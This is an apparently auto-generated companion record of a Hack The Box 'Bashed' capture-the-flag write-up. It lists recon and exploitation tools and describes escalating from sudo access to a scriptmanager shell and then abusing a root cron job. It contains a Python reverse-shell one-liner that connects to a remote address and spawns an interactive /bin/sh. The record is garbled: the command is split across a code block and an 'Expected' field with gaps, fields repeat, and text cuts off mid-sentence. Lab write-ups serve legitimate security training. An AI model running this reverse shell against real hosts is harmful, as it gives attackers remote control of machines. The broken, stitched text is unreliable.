# Bashed by Fiti

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1980A5B11D5541E9`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Bashed/fiti-bashed.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Bashed/fiti-bashed.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Nmap, Burpsuite, phpbash, web_delivery, shell_to_meterpreter, metasploit, cron, netcat.

## Concept

Nmap, Burpsuite, phpbash, web_delivery, shell_to_meterpreter, metasploit, cron, netcat.

## Objective

Reproduce the documented solution for Bashed by Fiti and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap, Burpsuite, phpbash, web_delivery, shell_to_meterpreter, metasploit, cron, netcat.

## Tools

nmap, gobuster, burpsuite, netcat, python

## Phases

### exploitation: ANYONE SOLVED THIS PROBLEM??

In order to bypass this problem, let’s make a walkaround. Remember our previous sudo –l and its “ scriptmanager:scriptmanager NOPASSWORD:ALL ”? Let’s try this way:  Execute /bin/bash as scriptmanager with sudo –u scriptmanager /bin/bash  As scriptmanager, you can go to scriptmanager’s home and see its content: two files   (test.py (owner scriptmanager) and test.txt (owner root)). Taking a look to test.py content we see it write some stuff into test.txt (how is it possible if test.txt owner i

```python
python -c 'import socket,subprocess,os;
```

**Expected:** s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);
...
s.connect(("{target_ip}",9999));os.dup2(s.fileno(),0);
os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);
...
p=subprocess.call(["/bin/sh","-i"]);'

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Bashed/fiti-bashed.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Bashed/fiti-bashed.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
